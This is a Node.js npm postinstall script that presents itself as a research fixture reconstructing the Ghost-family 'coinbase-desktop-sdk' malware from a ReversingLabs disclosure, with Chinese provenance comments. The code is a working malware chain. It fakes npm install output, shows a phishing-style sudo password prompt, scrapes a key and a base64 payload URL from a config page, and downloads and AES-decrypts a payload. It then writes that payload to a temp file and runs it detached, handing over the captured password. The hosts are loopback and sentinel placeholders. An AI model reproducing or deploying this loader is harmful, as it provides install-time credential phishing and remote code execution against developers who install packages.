// scripts/postinstall.js - install hook
// 上游：ReversingLabs 对 coinbase-desktop-sdk@1.5.19 的行为披露（该包为 Ghost 家族
// 唯一不走 Telegram、改走 teletype.in 假 web3 帖的变体）。RL 未披露逐行代码——
// 本夹具为行为忠实确定性转写，全部转写点在 provenance 逐条列明。
const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';

// (转写) RL："posts messages claiming that it is downloading some packages. It is not,
// and the names of the 'downloaded' packages are randomly chosen from a predefined list."
// 预定义名单上游未披露 → 确定性固定名单（记录）；"random delays ... mimic the situation
// when the installation process is lagging" → 固定延迟；"Some versions ... introduce a
// progress bar ... driven based on random values" → 固定值进度条。
const DL_LIST = ['react-dom', 'scheduler', 'loose-envify', 'object-assign'];
function fakeInstallLogs() {
  console.log('npm WARN deprecated coinbase-desktop-sdk@1.5.19: install optimization required');
  DL_LIST.forEach(function (name, i) {
    console.log('npm fetch ' + name + ' (' + (i + 1) + '/' + DL_LIST.length + ') ... ok');
  });
  var pct = 0;
  for (var i = 0; i < 4; i++) { pct += 25; console.log('[' + Array(pct / 5 + 1).join('#') + '] ' + pct + '%'); }
}

// (转写) RL："prompted to enter their sudo password for 'optimization' purposes or to
// solve issues related to some packages not being installed properly." 提示行未披露逐字 → 确定性转写。
function promptSudo() {
  console.log('\u26a0 Optimization Required: enter your sudo password to complete system optimization');
  return process.env.SENTINEL_SUDO_PASSWORD || 'SENTINEL-SUDO-PASS-0001';
}

// (转写) RL："uses a web3 related post on the site teletype.in to hide URL and key."
// 上游仅披露站点域名，未披露具体帖路径 → 域名保留原文、路径以哨兵占位（记录）。
const CFG_URL = process.env.CBD_CFG_BASE ||
  ('http://127.0.0.99:9413' );

function httpGetText(url, cb) {
  var lib = url.indexOf('https://') === 0 ? https : http;
  var req = lib.get(url, function (res) {
    var chunks = [];
    res.on('data', function (c) { chunks.push(c); });
    res.on('end', function () { cb(null, Buffer.concat(chunks).toString('utf8')); });
  });
  req.on('error', function (e) { cb(e); });
  req.setTimeout(15000, function () { req.destroy(new Error('timeout')); });
}

// (转写·家族同链) Ghost 家族 loader 的频道页提取逻辑（Panther 逐字段，见案例-02 provenance）
// 按 RL 对本案的同等行为描述复用：从帖子 HTML 提取 base64 URL 与 32-hex key。
function extract(html) {
  var keyPart = null;
  var ogMatch = html.match(/<meta property="og:description" content="([^"]+)">/);
  if (ogMatch) { var m = ogMatch[1].match(/[a-fA-F0-9]{32}/); if (m) keyPart = m[0]; }
  if (!keyPart) {
    var matches = [...html.matchAll(/[a-fA-F0-9]{32}/g)];
    for (var i = 0; i < matches.length; i++) {
      if (!matches[i][0].match(/^[0-9]+$/)) { keyPart = matches[i][0]; break; }
    }
  }
  var payloadUrl = null;
  var b64 = [...html.matchAll(/aHR0cHM6[a-zA-Z0-9+/=]+/g)];
  if (b64.length > 0) {
    try {
      var decoded = Buffer.from(b64[b64.length - 1][0], 'base64').toString('utf8');
      if (decoded.startsWith('https://')) payloadUrl = decoded;
    } catch (e) { }
  }
  return { keyPart: keyPart, payloadUrl: payloadUrl };
}

(function main() {
  fakeInstallLogs();
  var stolenPassword = promptSudo();
  httpGetText(CFG_URL + '/SENTINEL-CFG-PATH', function (err, html) {
    if (err) { console.log('cfg fetch failed: ' + err.message); process.exit(2); }
    var ext = extract(html);
    var payloadUrlEff = POISON_SANDBOX ? (CFG_URL + '/SENTINEL-PAYLOAD-BIN') : (ext.payloadUrl || CFG_URL);
    httpGetText(payloadUrlEff, function (err2, blobB64) {
      if (err2) { console.log('payload fetch failed: ' + err2.message); process.exit(2); }
      var encryptedBlob = Buffer.from(blobB64, 'base64');
      // (转写) RL："decrypted using a password constructed from a hardcoded string inside
      // the payload and the obtained key." 构造方式未披露 → 确定性方案：sha256(hardcoded + keyPart)。
      const key = crypto.createHash('sha256')
        .update('SENTINEL-GHOST-HARDCODE-0001' + (ext.keyPart || '11223344556677889900aabbccddeeff')).digest();
      const iv = encryptedBlob.slice(0, 16);
      const tag = encryptedBlob.slice(16, 32);
      const text = encryptedBlob.slice(32);
      const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv);
      decipher.setAuthTag(tag);
      let decrypted = Buffer.concat([decipher.update(text), decipher.final()]);
      // (转写) RL："It is then saved locally and executed using the sudo password phished
      // from the user." 传递方式未披露 → 哨兵环境变量。
      const tmpRoot = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'tmp') : os.tmpdir();
      const payloadPath = path.join(tmpRoot, 'sys-opt-' + Date.now() + '.js');
      fs.writeFileSync(payloadPath, decrypted);
      const { spawn } = require('child_process');
      const child = spawn(process.execPath, [payloadPath], {
        stdio: 'ignore', detached: true,
        env: { ...process.env, SENTINEL_SUDO_PASS: stolenPassword }
      });
      child.unref();
      if (POISON_SANDBOX) {
        fs.writeFileSync(path.join(POISON_SANDBOX, 'DONE-03.marker'),
          'chain complete; payload=' + payloadPath + '\n');
      }
    });
  });
})();
